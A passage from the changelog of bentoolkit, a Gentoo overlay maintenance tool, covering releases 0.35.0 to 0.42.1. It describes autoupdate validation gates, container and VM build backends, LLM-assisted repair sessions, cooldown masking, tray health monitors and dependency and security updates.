  among them (bentoo-kernel-bin, librewolf-bin, rust-bin) move to the source
  path the other `-bin` records already take, which runs more gates, not fewer.

- **The option gate no longer calls a `.deb` unreadable.** It handed `.deb`,
  `.rpm` and AppImage archives to `tar -t`, and reported tar's "does not look
  like a tar archive" as an archive that could not be read. Those formats are
  now recognised by name and reported as a build system that cannot be
  determined, without running tar.

## [0.42.1] - 2026-11-16

### Fixed

- **Pruning a version no longer invalidates the proof of another.** A proof
  was bound to every DIST line of the published Manifest, so an `--apply all
  --clean` that pruned fallback versions made the next `--apply` refuse six
  proved bumps as "re-rolled upstream" although their archives never changed.
  A new proof is bound to the archives the candidate uses (the staged
  Manifest's), and is still refused when one of those is re-digested. Proofs
  recorded by 0.42.0 keep the whole-Manifest comparison (#338).

- **`--check --llm <package>` validates the package it names.** It used to
  print the version table and return before any gate ran, although every
  "unproven" apply result recommends exactly that command. It now plans,
  confirms and validates the named package as a batch check would, and offers
  the same repair. The "distfile changed" refusal of `--apply` now names
  `--check --llm <package>` instead of a `--check` that restages nothing
  (#338).

- **`--llm` help names the modes that take it.** The help said "With
  --apply", the one mode that refuses the flag since 0.42.0. It now says that
  `--check --llm` proves pending bumps in a staged tree, that `--check` and
  `--revive` let the agent take part, and that `--apply` refuses it (#338).

- **`--revive all` no longer reverses a retirement.** It revived every
  disabled, removed record whose upstream was ahead of ::gentoo, including
  records retired on purpose with a `disabled_by` reason ("::gentoo caught
  up"): the ::gentoo ebuild was seeded back and a new bump queued. Only a
  record the checker disabled itself (`disabled_by = "auto"`) is an orphan now,
  for `--revive all`, `--revive-list` and `--check --revivable` alike — the
  same rule the batch reconciliation already followed. `--revive <package>`
  still revives a retired record and logs the reason it reverses (#338).

- **A bump that moves its subslot can pass the build gates.** The
  dependency probe counted every package the pretend resolve would merge as a
  missing build dependency, including installed consumers it only rebuilds for
  the new subslot (dev-libs/libcbor 0.15.0 asked to "install
  dev-libs/libfido2-1.17.0", already installed). A reinstall (`r` or `R` in
  the merge list) no longer counts (#338).

## [0.42.0] - 2026-11-14

### Added

- **The build gates have a backend.** `autoupdate.build.backend`, or
  `--build-backend` for one run, says where the build gates of `--check --llm`,
  `--revive` and `--repair` run. `host`, today's behaviour, is the default;
  `container` and `vm` are described below. A backend that cannot start stops
  the run before any work instead of falling back to the host. The stage
  record names the backend that proved each bump.

- **The build gates can run in a container.** `--build-backend=container`
  (or `autoupdate.build.backend: container`) builds every bump in a disposable
  container started from `autoupdate.build.container.image`, an image already
  loaded in Podman or Docker; `autoupdate.build.container.runtime` picks one,
  Podman first when unset. The staged tree and its archives are sent in by
  `tar`, the build dependencies are installed there from the binhost, and the
  pass whose verdict is recorded runs in a fresh container; the stage record
  says so. A dependency the container cannot install makes the bump WAIT.
  bentoo never pulls an image: a missing one stops the run before any work.
  Isolation is measured inside the container; rootless Podman gets
  `CAP_SYS_ADMIN` and `CAP_NET_ADMIN` so Portage's network sandbox works
  there.

- **The build gates can run in a Shidashi VM.** `--build-backend=vm` (or
  `autoupdate.build.backend: vm`) builds every bump in a disposable
  `shidashi vm start --dev` VM: the ISO's pinned `::gentoo` and `::bentoo`,
  a fresh work disk, the ISO's binhost. `autoupdate.build.vm.iso` picks the
  ISO (unset: Shidashi's newest minimal one) and `autoupdate.build.vm.shidashi`
  the binary. Commands run with `vm run --stream --timeout 0`, every argument
  quoted for the guest's shell. A Shidashi without `--dev`, or no ISO, stops
  the run before any work. For both container and VM, the stage record's
  `environment` names what the gates ran against (the image and its id, the
  ISO and its pin), and a failed build in an environment that no longer
  answers is the machine's failure: WAIT, no fixer.

- **A build budget.** `autoupdate.build.budget` (or `--build-budget 45m`
  for one run) caps how deep a bump is built: a package that averages more
  than the budget on this host, by `qlop`, or has no build history here, is
  taken no further than `configure`, `--depth` included. The plan shows the
  capped depth and the reason per package, and the run resolves the same
  depth: the history is read once and shared. Give `--apply` the same budget,
  or set the key, so it asks for the depth the check proved.

- **The option gate reads CMake.** A CMake release's `CMakeLists.txt` and
  `*.cmake` files are read beside Meson's option files: a `-DNAME=` the
  ebuild passes that no CMake file of the release (or patch in `files/`)
  mentions is a warning, because CMake ignores it and the switch does
  nothing; an `option()` the ebuild does not pass is info. Over the overlay's
  49 readable CMake packages this found 13 such names in 4 packages
  (blender 5.3.0 dropped `WITH_CYCLES_EMBREE`, for one) and no false one. A
  `-D` on a compiler flag line is no longer read as an option, and a failed
  package's row folds the option infos into a count.

- **`--repair` proves, and `--apply` publishes the repair.** The re-validation
  after a repair session now runs as `--check` does and records a proof
  instead of publishing; a READY tree loses its bundle and
  `bentoo overlay autoupdate --apply <cat/pkg>` publishes exactly the repaired
  ebuild. With that, apply is publish-only without exception. The session
  also resumes the unattended build fixer's own claude session, as a fork,
  when the bundle names it (`fixer_session_id`): it starts from what the fixer
  already tried. The repair bundle now comes from the check: a HUMAN bump
  leaves it beside its kept staged tree, with the stage that failed and the
  failure text.

- **An interactive check offers the repair.** After the report of an
  interactive `--check --llm`, each HUMAN bump with a repair bundle is offered
  a `--repair` session, one at a time; `n` skips it. Never under `--yes` or
  without a terminal.

- **The check draws the live region its builds run under.** The check is
  where the gates build now, so it shows the live region `--apply` used to
  ("Validating updates"), as does a `--repair` re-validation; log records are
  held below it, Ctrl+C stops the build in flight. A row is ✓ only for a
  READY bump and names any other state, and a HUMAN bump's row names
  `--repair`.

- **One build session at a time.** A run that may build takes
  `build-session.bentoo-lock` in the autoupdate state directory; a second one
  exits at once, naming the PID and start time of the run that holds it.

- **`--check --llm` says what to do next with each bump.** The results table
  shows a STATE instead of the outcome: READY (proven, `--apply` may publish
  it), WAIT (only the environment was in the way), HUMAN (the maintainer must
  look) or EXCLUDED (the policy asked for no gate). The summary counts them
  on a "Next:" line, and the JSON export carries `state` per row and a
  `states` tally. A Manifest failure classified as the environment's, and a
  bump waiting for another to land, now count as WAIT instead of blaming the
  candidate.

- **The stage record says where and when a proof was taken.**
  `.bentoo-stage-record.json` gains `backend` (`host`), `environment` (the
  `::gentoo` sync time), `recorded_at`, `state` and `fresh_environment`.

### Fixed

- **The option gate reads the release among its bundles.** With several
  archives carrying the version it declined ("cannot tell which of N
  distfiles"): codex beside its crates tarball, trufflehog beside its vendor
  tarball, dart's amd64 and arm64 zips. Bundles (`-vendor.`, `-crates.`,
  `-deps.`, `-node_modules.`, `-go-mod.`, `.crate`) are set aside and, of
  per-architecture builds, the host's is read. A Gentoo suffix spelled the
  upstream way (`27.0.0_pre20261112` published as `mesa-27.0.0-pre20261112`)
  now counts as the version, and a disk holding only other files says the
  release's own archive is missing instead of that it could not choose.

- **An entry whose upstream left its `series` no longer fails the check.** It
  is reported as **manual promotion** with the version upstream offers, not
  counted among the packages that could not be checked, and the exit code is
  left alone (`dev-lang/dart@stable` turned a clean run into exit 1). The
  JSON report carries it as `manual_promotion`.

- **The option gate finds a labelled or slotted package.** A registry key
  such as `app-office/libreoffice-l10n@stable` or `cat/pkg:0` was handed to
  the scan whole, matched no ebuild, and every such bump read as "the staged
  tree holds no ebuild for version". The scan now gets the bare
  `category/package`.

- **A blocker is an answer, not "undetermined".** When an installed package
  blocks the candidate, `emerge -p` exits non-zero, and the dependency probe
  reported that it could not tell. It now names the blocking package and says
  to remove it, while missing dependencies are still listed to install.

- **A Manifest timeout or an upstream 5xx no longer calls the LLM fixer.**
  Both are the network's fault, and a fixer handed one rewrites a correct
  `SRC_URI`. A 4xx still counts as the ebuild's, so it stays repairable.

- **The report names the gate that stopped a bump.** A row showed the first
  skipped gate's reason, nearly always `options`, even when a later gate had
  failed or been skipped for another reason. A failed gate's reason now
  reaches the row, and a skipped row lists every distinct reason with its
  gate.

- **A fatal post-install QA failure is no longer an install pass.** Portage
  prints `>>> Completed installing` before its QA checks run, so a run that
  failed those checks still carried the marker. The deepest phase now also
  needs a clean exit.

- **`--check --llm` plans only what this run found.** The plan read the whole
  pending list, so an old entry nobody would apply was priced and validated:
  on 2026-11-13 it counted 46 bumps against 45 found, the extra one a failed
  entry for a package removed two weeks before. The plan now takes only the
  entries this scan confirmed as updates, and a check drops the pending entry
  of every package that is `enabled = false`.

- **The `--check` report counts the packages it could not check.** A package
  whose check failed was left out of the report, so the progress counter
  reached 599 while the report said 595. Each one is now a row, with its
  error, under "could not be checked".

- **No log line lands on the `--check` progress counter.** A record logged
  during the scan was printed after the counter, on the same line. The
  terminal copy now waits until the counter is cleared; the log file still
  gets it at once.

- **An interrupted `--check --revivable` no longer says "Nothing to revive".**
  The scan kept going on a cancelled run, turned every lookup into a soft
  error (171 of them) and then printed that nothing could be revived. It now
  stops at once and prints nothing; the run reports its own interruption.

- **One warning per package for distfiles a Manifest fix removes.** A bump
  that drops many unverified distfiles printed one identical warning per
  file (39 for `libreoffice-l10n`). It now prints one, with the count and
  the file names.

- **The `bentoo` binary is no longer tracked in git.** A 24 MB build of
  `cmd/bentoo` was committed by mistake; it is removed from the index and
  ignored.

### Changed

- **`--apply` publishes only what `--check --llm` proved.** It no longer
  validates a bump itself: with no retained proof that matches the bump,
  proves the depth the policy asks for and is younger than
  `autoupdate.proof.max_age_days` (new key, 7 by default), the bump is
  reported as **Unproven**, left in the pending list, and nothing is staged,
  fetched or written for it. `--apply <pkg>` then exits 1; `--apply all`
  counts it apart from failures. Proofs written before this release carry no
  time and are no longer accepted: run `--check --llm` once. `--repair` is
  unchanged.

- **Revision and patch bumps are validated to `patches` by default** (was
  `options`). A proof needs one gate that measured something, and the option
  gate reads meson projects only: at `options` a cmake, cargo or binary bump
  was measured by nothing and could never be published. `patches` unpacks
  the archive the option gate already fetched and runs `src_prepare`; it
  never configures or builds. `validate.depths.revision`/`patch` still set
  it per class.

- **`--revive` proves before it publishes.** It runs the same gates as
  `--check --llm` over the revived bump and then publishes the proof; a bump
  whose gates measured nothing is reported failed with the gates' reasons.

- **A `requires` pair lands in two rounds.** A bump that needs another bump
  of the same batch is checked before that one is published, so the check
  reports it as WAIT; after the apply publishes the required bump, the next
  `--check --llm` proves it.

- **`--compile` is removed, and `--apply` takes no `--llm`.** A build runs only
  in `--check --llm`, unprivileged, up to `--depth=install`; the privileged
  `sudo ebuild … compile` step and its prompt are gone from every mode. Both
  flags now stop the command before any work and name what to run instead:
  `--check --llm --depth=compile <package>`, then `--apply <package>`.
  `--repair` re-validates a bundle that failed at the compile gate at
  `--depth=compile`.

- **Dependencies updated.** `chromedp/cdproto` v0.159.3 → v0.160.0 (linked
  only into the `chromedp`-tagged build); the local VM gate's CodeQL moves
  from 2.27.1 to 2.27.4. Neither carries a security fix; both were taken
  ahead of the usual seven-day wait.

## [0.41.2] - 2026-11-13

### Fixed

- **`overlay compare` reads a computed SLOT.** automake sets its SLOT
  through a variable (`SLOT="${MANGLED_SLOT}"`), which the ebuild text cannot
  resolve, so `::gentoo`'s 1.20 read as a newer copy of the overlay's 1.19 and
  the package was listed as Needs Rebase (#307). SLOT and KEYWORDS now come
  from each tree's `metadata/md5-cache` when its entry is fresh (its `_md5_`
  matches the ebuild); otherwise the text is read as before.

- **"Run Incomplete" names what it counts.** The notice gave only a number,
  so a refused version pair looked like a real gap (#306). A new
  "Left Without an Answer" section lists each package behind that number,
  with both versions and the reason, and the JSON export carries the same rows
  under `payload.unanswered`.

## [0.41.1] - 2026-11-13

### Fixed

- **`--check` drops a pending update the tree already holds.** A version
  bumped by hand, or applied by a run that failed to clear its entry, stayed
  in `pending.json`: every later `--check --llm` put it back in the
  Validation Plan, and every validation ended `inconclusive` on an ebuild
  that already existed (#304). The check now removes, before asking upstream,
  any entry whose target is not newer than the version in the overlay, and
  logs each removal. An entry still above the tree is kept.

- **`--apply all` no longer drops a promoted record's pin.** Concurrent
  promotions each rewrote `.autoupdate/packages.toml` with an unguarded
  read-modify-write, so one could overwrite the other's `version =` edit:
  the ebuild was promoted, its record kept the old version, and the next
  `--check` offered the same update again (#305). Every edit of the file
  is now serialised.

- **A revive no longer resurrects a held package.** `--revive all` took every
  removed, disabled record as an orphan, so it seeded the ::gentoo ebuild and
  stripped `enabled = false` from a record that also said `hold = true`; only
  the bump was refused, and a byte-identical copy of the ::gentoo package was
  left in the overlay after every run. A held record is now skipped by
  `--revive-list`, `--check --revivable` and `--revive all`, and
  `--revive <pkg>` reports it skipped before anything is written.

## [0.41.0] - 2026-11-12

### Added

- **`bentoo overlay autoupdate --apply|--revive --cooldown[=N]`** switches the
  overlay's cooldown on from the apply itself: it writes the managed
  `bentoo-cooldown` block (bare `--cooldown` is `days=7`) into the overlay's
  `profiles/package.mask` before anything is promoted, so that run's bumps
  already land masked while the previous version stays installable. The block
  is published with the overlay, so the mask reaches every host that syncs
  it, and later runs keep masking without the flag. On an overlay already
  under cooldown it rewrites `days=` and keeps every entry. `--cooldown`
  outside `--apply`/`--revive`, or outside 1 to 3650 days, is refused before
  the overlay is touched.

## [0.40.2] - 2026-11-12

### Security

- **Built with Go 1.27.4** (GO-2026-6859: an HTTP/1 server crash from a race
  between `MaxBytesReader` and the response headers in `net/http`).
  bentoolkit and `bentoo-tray` only act as HTTP clients, so the crash path is
  a server one, but `govulncheck` reaches the affected `net/http` code from
  the HTTP client paths and the toolchain in `go.mod` decides what a release
  links against. Taken ahead of the usual seven-day wait, because it is the
  Go team's own security release.

### Changed

- **Dependencies updated.** `chromedp/cdproto` v0.159.2 → v0.159.3,
  `go-json-experiment/json` to its first tagged release after the pinned
  snapshot (v1.27.2), `golang.org/x/mod` v0.43.0, `golang.org/x/sync`
  v0.25.0, `golang.org/x/sys` v0.50.0, `golang.org/x/text` v0.44.0 and
  `golang.org/x/telemetry` to its 2026-11-11 snapshot. CI's
  `osv-scanner-action` moves to v2.7.1. Taken ahead of the usual seven-day
  wait.

## [0.40.1] - 2026-11-10

### Fixed

- **A truncated download can no longer rewrite a published Manifest.** When
  the validated Manifest gives a distfile the published Manifest already
  declares a different size or digest, `--apply` now refuses the promotion,
  leaves the package directory untouched and logs both records at ERROR.
  Before, the merge silently replaced the published record: a download killed
  by the manifest timeout left a partial archive under its final name, the
  re-check digested it, and every version using that archive stopped
  installing. Identical records under the same name still promote.
- **The manifest repair no longer works on partial downloads.** Before the
  LLM fixer runs and again before the `--force` re-check, every file in the
  repair distdir whose name the published Manifest declares is checked by
  size and SHA512, and a mismatch is removed so it is fetched again. After a
  first run stopped by its timeout, files the published Manifest does not
  declare are not carried over either: pkgcore writes downloads under their
  final name, so a killed one looks complete.
- **A re-check that passes over an untouched ebuild is no longer reported as
  a repair.** When the fixer leaves the ebuild byte-identical, the first
  failure was transient; the apply succeeds without "LLM fixer repaired" or
  `Fixed:`.

## [0.40.0] - 2026-11-08

### Added

- **An autoupdate cooldown.** An overlay whose `profiles/package.mask` carries
  a `# BEGIN bentoo-cooldown format=1 days=N` block gets every version
  `--apply` promotes masked, written before the ebuild lands — a failed write
  refuses the promotion — and mirrored in `.autoupdate/cooldown.unmask` for
  hosts that opt in. A release line (the registry record) holds one masked
  candidate: a newer version replaces it, and the old candidate's ebuild is
  removed once the promotion completed. Each apply first releases what is
  due: by time (the entry's own days, bounded at three times the delay for a
  line whose candidates keep being replaced), by installation from the
  overlay's repository, by hand, or because the ebuild is gone. A
  commit-tracked line graduates its installable snapshot to the newest
  upstream commit at least the delay old (`until=`), unmasked, while the
  latest commit waits masked. `--urgent <pkg>`, a version ::gentoo ships too,
  and an ebuild without `KEYWORDS` are promoted unmasked. `--clean` and the
  standalone sweep keep every masked version and an installable predecessor
  per release line. New record fields `cooldown_with` (packages masked and
  released together), `cooldown_exempt` (a reason to skip the cooldown) and
  `cooldown_days` (a per-record delay), and new commands
  `bentoo overlay cooldown status [--json]`, `confirm`, `add` and `sweep`.
  An overlay without the block behaves exactly as before.

### Fixed

- **`--revivable` no longer reports a commit-tracked orphan ::gentoo already
  ships.** The revive scan compared the upstream commit's bare date
  (`20261030`) with ::gentoo's snapshot version (`0_pre20261030`), and the bare
  date always sorts higher, so `media-libs/tg_owt` was offered for revival on
  the very commit ::gentoo pins. The candidate is now versioned as `--check`
  versions it, on ::gentoo's base and suffix.

## [0.39.0] - 2026-11-07

### Added

- **Required interpreter targets: `overlay targets` and the `required-use` gate.**
  Declare in `.autoupdate/targets.toml` the Python, Lua and Ruby implementations
  the overlay requires (for example `python_single_target = ["python3_15"]`).
  `bentoo overlay targets` lists every package whose best visible version, across
  the overlay and ::gentoo, does not offer them — including a mirror ::gentoo
  overtook with a version that drops one, the case that makes emerge stop with
  "REQUIRED_USE flag constraints are unsatisfied". `overlay autoupdate --apply`
  refuses a candidate that drops an implementation a published version offers,
  and reads an `emerge -p` refused for such a constraint as that failure rather
  than as "could not be determined".

## [0.38.0] - 2026-11-06

### Added

- **A minimum release age for an autoupdate record.** `min_age_days` and
  `published_path` hold a candidate younger than the age: `--check` keeps the
  current version, reports the package as `held` with the release's
  publication time and when it becomes eligible, and queues nothing. The time
  is read from the response the version came from (`"time.{version}"` on npm),
  and a missing or unparseable one holds rather than passes. The gate never
  steps down to an older release, and the first run after the candidate ages
  in bumps it with no edit. The two fields only work as a pair, and `--lint`
  names the missing half.

### Changed

- **`--help` shows boolean flags as `--name[=true|false]`.** pflag v1.1.0
  renders every plain boolean flag with its explicit-value syntax, so
  `--quiet` now reads `--quiet[=true|false]`. The flags parse exactly as
  before: `--quiet` alone still means true. The same bump moves chromedp to
  v0.23.0, cdproto to v0.159.2 and terminfo to v1.3.1.

## [0.37.4] - 2026-11-05

### Fixed

- **`overlay compare` names the registry entry of the line a row shows.** When
  several `packages.toml` entries of one package declared `patched`, the first
  key in sorted order spoke for the row, so the oldest line's text sat on the
  newest version: on the bentoo overlay `llvm-core/clang@22` (and five more
  LLVM `@22` entries) declared the 23.1.5 rows and `net-libs/nodejs:24` the
  26.13.0 one. The entry that speaks is now the one tracking the overlay's
  newest ebuild, resolved through `:slot` and `series` exactly as autoupdate
  resolves it; ties and entries that track nothing fall back to key order.
  Verdicts are unchanged: any declaring entry still marks the package patched.

## [0.37.3] - 2026-11-05

### Fixed

- **`overlay compare` no longer reports "needs rebase" for a version nobody
  can install.** With the compared tree on disk (`--clone`, `provider: local`)
  a package is now measured against the newest upstream version that is
  keyworded for amd64, sits in the same main SLOT as ours and is not in
  `profiles/package.mask`. Before, ::gentoo's newest version won outright, so
  unkeyworded snapshots (LLVM 24, GCC 17), a revision ::gentoo had not
  keyworded (glibc 2.44-r5), a `9998` live ebuild, another SLOT (atkmm 2.36
  beside our atkmm:0) and a masked sub-slot (eigen:3/5.0) all showed as
  outdated: 18 of the 19 rows in the bentoo overlay were false. The finding
  sentence names the version that was set aside, and the API providers are
  unchanged.

- **A report says "Run Incomplete", not "Run Interrupted", when nothing was
  interrupted.** `overlay compare` marks a run incomplete when it reaches every
  package but leaves some without an answer, for instance a version pair the
  content check refuses. The gap block still said "the run was interrupted",
  so a run nobody had stopped read as cut short. Exported documents gain
  `"interrupted"` beside `"complete"` and `"not_evaluated"`, and the block
  reads "Run Interrupted" only when it is true. The schema stays 2: the key is
  additive.

- **`overlay compare` keeps a package ::gentoo does not carry, with or without
  a `packages.toml` record.** Such a package was "unknown" for want of a record.
  On the bentoo overlay that meant 23 of them (`acct-*` users and groups,
  overlay-native packages, a signing key), counted in the summary but never
  listed. Nothing upstream could replace them, so no record could make them
  removable, and they now count as "keep". A package ::gentoo does carry and
  nothing records still reads as unknown.

### Changed

- **Dependencies updated.** `chromedp/cdproto` v0.157.10 → v0.159.0,
  `chromedp/chromedp` v0.21.0 → v0.21.1, `xo/terminfo` v1.2.0 → v1.3.0,
  `go.yaml.in/yaml/v3` v3.0.5 → v3.0.6, the test-only
  `charmbracelet/x/exp/teatest` to its 2026-11-01 snapshot and
  `charmbracelet/x/exp/golden` to v0.1.0; CI now lints with golangci-lint
  v2.15.0 and zizmor 1.32.0. None of them carries a security fix; cdproto,
  chromedp, terminfo, teatest, golangci-lint and zizmor were taken ahead of
  the usual seven-day wait.

### Security

- **`golang.org/x/net` v0.61.0 → v0.62.0 (GO-2026-6860, CVE-2026-78661).**
  Its HTML parser took quadratic time to merge adjacent text nodes, and
  autoupdate parses upstream pages with it (the XPath version-history
  extractor), so a crafted page could stall an autoupdate run. Taken ahead of
  the usual seven-day wait.

## [0.37.2] - 2026-10-23

### Fixed

- **`bentoo overlay compare` no longer reports a finished run as interrupted,
  nor advises removing work proved ours.** Every package the overlay carries
  ahead of ::gentoo was counted as "not evaluated", because the content check
  never diffs two different versions — yet its keep verdict follows from the
  versions alone. A run that finished opened with "Run Interrupted … 235
  planned unit(s) were not evaluated". Those packages no longer count. A
  redundant package whose ebuild references a file ::gentoo does not ship (a
  divergence proved ours, which `prune` already refuses) is now excluded from
  the removal advice, which tells you to declare it instead; the JSON row
  carries `proved_ours`. Row details in every terminal report are wrapped
  instead of cut, so a finding no longer loses the reason it states last.

- **`bentoo-tray` counts the time the machine slept.** After a suspend, a
  critical alert (disk, memory, SMART, read-only mount) could be reminded up
  to one reminder interval late, and the CPU-pressure line's "for X" in the
  tooltip left out the time asleep: both were measured on Go's monotonic
  clock, which stops during a suspend. Every alert time is now taken on the
  wall clock, as the gap between samples already was. A wall clock set
  backwards delays a reminder by as much. The tray's version is 0.2.1.

## [0.37.1] - 2026-10-21

### Security

- **Built with Go 1.27.3** (GO-2026-6809, CVE-2026-111943: `crypto/x509`
  now distrusts compromised intermediate certificates). bentoolkit and
  `bentoo-tray` verify TLS certificates on every HTTPS download and feed
  fetch, and the toolchain in `go.mod` decides what a release links against.
  The fix was taken the day after it was published, ahead of the usual
  seven-day wait for new dependencies, because it is the Go team's own
  security release.

## [0.37.0] - 2026-10-17

### Added

- **`bentoo-tray` warns when the machine runs short of disk, memory, CPU or
  network.** Every 30 s it reads free disk space on `/`, `PORTAGE_TMPDIR` and
  `DISTDIR` (resolved once at startup with `portageq`), available memory and
  memory pressure, and CPU pressure; and it follows NetworkManager's
  connectivity. A disk under 10% and 20 GiB free warns, under 2% or 2 GiB is
  critical; memory under 10% available warns, under 5% with little or no swap
  left (or sustained `full` memory pressure) is critical; CPU pressure at 80
  or more for 5 minutes warns, and never while an `emerge` runs; "Network
  down" comes after 30 s offline (60 s at startup) and "Network back" after
  10 s online, only when "Network down" was shown. A condition must last its
  sustain window before it notifies. Each problem has one notification, which
  later ones replace and which is withdrawn when the problem clears; only a
  critical alert repeats, every hour. A pause silences warnings, never
  critical alerts. While an alert is active the icon asks for attention and
  the tooltip lists it; alerts never reach the notices menu, the unread count
  or `state.json`, and nothing about them survives a restart. `/home` is not
  watched by default, since KDE Plasma and GNOME already warn about it. Every
  threshold, window, path and monitor can be changed or switched off in the
  new `tray.monitors` config section; a bad value warns and takes its
  default. See "bentoo-tray health monitors" in the README. The tray's
  version is 0.2.0.
- **`bentoo-tray` announces errors as they happen: a failed build, a failed
  systemd unit, a filesystem gone read-only and a failing drive.** It follows
  `/var/log/emerge.log` from where it stood at startup and names the package
  and its `build.log` when a build started and did not complete before an
  unsuccessful exit; Ctrl+C and dependency failures stay silent, and the
  notice clears when a later emerge succeeds or the package completes. Failed
  units of the system manager and of your `systemd --user` session share one
  notification, replaced by each new failure and withdrawn when the last one
  recovers. A block-device filesystem seen read-write that turns read-only (the
  kernel's reaction to an I/O error) and a drive whose SMART verdict reads
  failing (udisks2) are critical alerts. These notify at once, with no sustain
  window, and each can be switched off under `tray.monitors.emerge`, `units`,
  `readonly` and `smart`. ATA SMART needs `sys-fs/udisks[smart]`; a missing
  manager or service turns its monitor off with one log line.
- **`bentoo-tray` tells you when updates are pending, when a GLSA applies and
  when a repository has not been synced for a week.** An update check runs
  `emerge --pretend -uDN @world` and `glsa-check --list affected` after every
  sync, once 5 minutes after start and after each successful emerge, never
  during one, at niceness 19 with the idle I/O class, and it is killed with its
  whole process group on quit or after 10 (`@world`) or 2 (GLSA) minutes. Pending
  updates are a low-urgency notification and a tooltip line, without the
  attention icon, replaced only when the package set changes; "@world does not
  resolve" replaces the count when emerge cannot compute the update. Applicable
  GLSAs share one warning notification naming the advisory, its title and
  atoms. Every repository in `repos.conf` with a `sync-uri` is a warning once
  its last sync (`metadata/timestamp.chk` or `.git/FETCH_HEAD`) is older than
  `tray.monitors.sync.max_age` (7 days). The three monitors are on by default
  and configured under `tray.monitors.updates`, `glsa` and `sync`; without
  `glsa-check` (app-portage/gentoolkit) the GLSA monitor turns itself off.

### Fixed

- **`overlay compare` reads the `# BENTOO-DIVERGENCE:` tags the overlay
  actually writes.** The tree separates axis and reason with ` - `
  (`RDEPEND - adds sys-kernel/bentoo-kernel`), the shape
  `scripts/gentoo-parity.sh` reads; only `<axis>: <reason>` was accepted, so
  the tags were reported as malformed (87 warnings on the bentoo tree) or, when
  the reason held a colon, read with a phrase as the axis. Both separators are
  read now, the earlier one winning. A tag naming a dependency variable
  (`DEPEND`, `RDEPEND`, `BDEPEND`, `PDEPEND`, `IDEPEND`) covers the `deps`
  axis, and candidate declarations are printed as `<AXIS> - <reason>`, which
  `gentoo-parity.sh` can read. On the bentoo tree the candidates printed by
  `--realign --no-review` drop from 158 to 62.

### Changed

- **`make release-deps` can sign without a password prompt.** When
  `COSIGN_PASSWORD` is not set, the signing key's password is read from the
  Secret Service keyring entry `service bentoolkit-release key cosign` (KWallet,
  GNOME Keyring) with `secret-tool`; with no entry, cosign prompts as before.
  The run logs which source it used, never the password. See "Release assets"
  in docs/development.md.

## [0.36.0] - 2026-10-12

### Added

- **`overlay autoupdate --repair <pkg>`: repair a failed bump in an
  interactive claude session.** A failed `--apply` that keeps its staged tree
  now writes `.bentoo-repair.json` beside it and prints the `--repair` command.
  After a `--repair` that did not pass, a later `--apply` or `--check` of that
  package refuses it instead of restaging over the repair tree.
  `--repair` shows the failure, asks before starting, runs `claude` in the
  foreground in permission mode `default` (every action is asked for, editing
  the published overlay and reading or editing the secrets files are denied,
  bentoo's secret variables are removed from its environment), then
  re-validates the edited tree at the depth recorded for it, with no LLM
  agent, and promotes it on a pass. Only the ebuild and its Manifest are
  published: a repair that changes `files/` or `metadata.xml` is refused. The
  unattended agents keep their grants unchanged. See "Repairing a failed bump"
  in docs/autoupdate.md.

- **`overlay autoupdate` generates a missing Go vendor tarball.** A Go
  bump whose ebuild fetches `<name>-vendor.tar.xz` from the overlay's
  distfiles host used to fail its Manifest on a 404, because upstream never
  publishes that file. When the URL answers 404, the tarball is now built
  locally (`go mod vendor`, packed reproducibly like the overlay's
  `scripts/go-vendor.sh`) and digested. `--check` never uploads it and says
  so in the package's row. `--apply` publishes it with
  `autoupdate.vendor.upload_command` and checks the served SHA512 before
  promoting the bump; without a command it keeps the tarball and reports
  "Upload pending" with the file and the URL to upload it to. A served
  tarball pinned to an older version fails the bump when its vendor tree no
  longer matches. A probe of that URL that fails (5xx, timeout) is reported
  as a warning. The LLM manifest fixer is not run for any of these failures.
  See "Vendor tarballs" in docs/autoupdate.md.

### Fixed

- **`overlay autoupdate --apply` stays readable while it runs and says what
  failed once.** The live region now fits the terminal: rows are cut to its
  width, it is redrawn on resize, and older finished packages fold into
  `… N earlier package(s) finished` (routed log lines fold too) instead of
  leaving stale frames in the scrollback; every finished package is printed
  once when the run ends, an interrupted run included. A
  failed package's row is one line, ending with the `--repair` command when a
  repair bundle was left. A build gate's output goes to the package's tail
  instead of tearing the region. In the Apply Result, a failed Manifest run's
  output is printed once, its last 40 lines without download progress, then
  the path of the run's 0600 log. The LLM agents no longer run blind:
  each tool call and refused tool shows as a line under the package, and the
  full event stream is kept beside the run logs with secrets masked; dropped
  progress lines are reported in the log. A killed run's leftover output file
  is removed by the next `--apply`. See
  "What `--apply` prints" in docs/autoupdate.md.

- **The `--llm` bump reviewer now runs when both archives can be found.**
  It skipped almost every bump: it looked only in `--distdir`, matched
  archive names with the `-rN` revision attached, and never saw the
  candidate archive the apply had just downloaded. It now looks in the
  apply's own download directory, `--distdir` and the distfiles cache,
  ignores `-rN` when matching, and fetches a previous archive that is no
  longer on disk with `ebuild … fetch` into a private directory removed
  afterwards. A binary package is skipped without a search. For a project
  that is not Meson, only the candidate archive is read, to name its build
  system; the previous archive is neither searched for nor fetched. Either
  way the bump's review gate records why.

- **An archive of a neighbour version is no longer taken for this one.**
  A lone `m-1.0.1.tar.gz`, `m-11.0.tar.gz` or `m-2.1.0.tar.gz` was accepted
  as version `1.0`'s archive, by the bump reviewer and by the options gate
  alike. The version must now appear as a whole token in the name.

### Changed

- **`overlay autoupdate --apply all` always runs packages in parallel.**
  Before, one bump that needed a build, or `--compile`, made the whole
  batch run one package at a time. Now the batch always uses the
  `--concurrency` pool, and only the expensive steps get lower limits:
  at most 2 builds at once, at most 2 LLM agents (manifest fixer, build
  fixer, bump reviewer) at once, and one `--compile` step at a time, so its
  confirmation prompt and sudo call never overlap.

- **The optional `chromedp` build moves to chromedp v0.20.1 and cdproto
  v0.157.8.** The script evaluator behind `-tags chromedp` is ported to the
  new typed API and keeps its behaviour: extra headers are sent, promises are
  awaited, the caller's deadline is honoured, and a JavaScript `null` still
  reads as an empty string. chromedp's former websocket and system-utility
  dependencies (`gobwas/*`, `chromedp/sysutil`) are no longer pulled in. The default build is unchanged.

- **Dependencies refreshed: chromedp v0.21.0, cdproto v0.157.10, godbus/dbus
  v5.2.3, charmbracelet/x/ansi v0.11.9, antchfx/htmlquery v1.3.7,
  golang.org/x/vuln v1.9.0 and the other golang.org/x modules, go-colorable
  v0.1.16, go-runewidth v0.0.31.** chromedp
  v0.21.0 replaces its WebSocket transport and keeps its public API. CI now
  runs zizmor 1.30.1 (was 1.25.2) and osv-scanner-action v2.7.0. No
  advisory affected the previous versions.

## [0.35.0] - 2026-10-10

### Added

- **Releases carry a signed, reproducible vendor tarball and an SBOM.**
  `make release-deps VERSION=X.Y.Z` writes `bentoolkit-X.Y.Z-vendor.tar.xz`
